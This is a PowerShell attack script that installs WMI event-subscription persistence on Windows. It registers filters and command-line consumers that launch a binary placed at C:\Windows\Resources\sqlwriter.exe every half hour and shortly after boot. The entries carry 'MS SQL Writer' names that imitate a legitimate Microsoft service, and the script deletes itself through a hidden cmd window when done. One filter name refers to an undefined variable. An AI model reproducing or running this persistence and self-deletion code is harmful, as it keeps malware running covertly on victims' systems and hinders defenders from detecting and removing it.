$PayloadPath = "C:\Windows\Resources\sqlwriter.exe"
$PayloadArgs = "C:\Windows\Resources\sqlwriter.exe"
$DisplayNameA = "MS SQL Writer"
$DisplayNameB = "MS SQL Writer 64-bit"

$PayloadPath2 = "C:\Windows\Resources\sqlwriter.exe"
$PayloadArgs2 = "C:\Windows\Resources\sqlwriter.exe"

$Namespace = "root\subscription"

Get-WmiObject -Namespace $Namespace -Class __FilterToConsumerBinding | Where-Object { $_.Filter -match $DisplayNameA -or $_.Filter -match $DisplayNameB } | Remove-WmiObject
Get-WmiObject -Namespace $Namespace -Class CommandLineEventConsumer | Where-Object { $_.Name -match $DisplayNameA -or $_.Name -match $DisplayNameB } | Remove-WmiObject
Get-WmiObject -Namespace $Namespace -Class __EventFilter | Where-Object { $_.Name -match $DisplayNameA -or $_.Name -match $DisplayNameB } | Remove-WmiObject

Write-Host "[*] Clean."

$Filter30 = Set-WmiInstance -Namespace $Namespace -Class __EventFilter -Arguments @{
    Name = $DisplayName
    EventNamespace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND (TargetInstance.Minute = 0 OR TargetInstance.Minute = 30) AND TargetInstance.Second = 0"
}

$Consumer30 = Set-WmiInstance -Namespace $Namespace -Class CommandLineEventConsumer -Arguments @{
    Name = $DisplayNameB
    ExecutablePath = $PayloadPath
    CommandLineTemplate = $PayloadArgs
}

Set-WmiInstance -Namespace $Namespace -Class __FilterToConsumerBinding -Arguments @{
    Filter = $Filter30
    Consumer = $Consumer30
}

Write-Host "[+] $DisplayNameA set!`n"

$FilterBoot = Set-WmiInstance -Namespace $Namespace -Class __EventFilter -Arguments @{
    Name = $DisplayNameB
    EventNamespace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240 AND TargetInstance.SystemUpTime < 325"
}

$ConsumerBoot = Set-WmiInstance -Namespace $Namespace -Class CommandLineEventConsumer -Arguments @{
    Name = "MS SQL Writer Consumer"
    ExecutablePath = $PayloadPath2
    CommandLineTemplate = $PayloadArgs2
}

Set-WmiInstance -Namespace $Namespace -Class __FilterToConsumerBinding -Arguments @{
    Filter = $FilterBoot
    Consumer = $ConsumerBoot
}

Write-Host "[+] $DisplayNameB set!"

$Self = $MyInvocation.MyCommand.Path
if (Test-Path $Self) {
    Start-Process cmd.exe -ArgumentList "/c timeout /t 2 >nul & del ""$Self""" -WindowStyle Hidden
    Write-Host "`n[*] Enjoy!"
}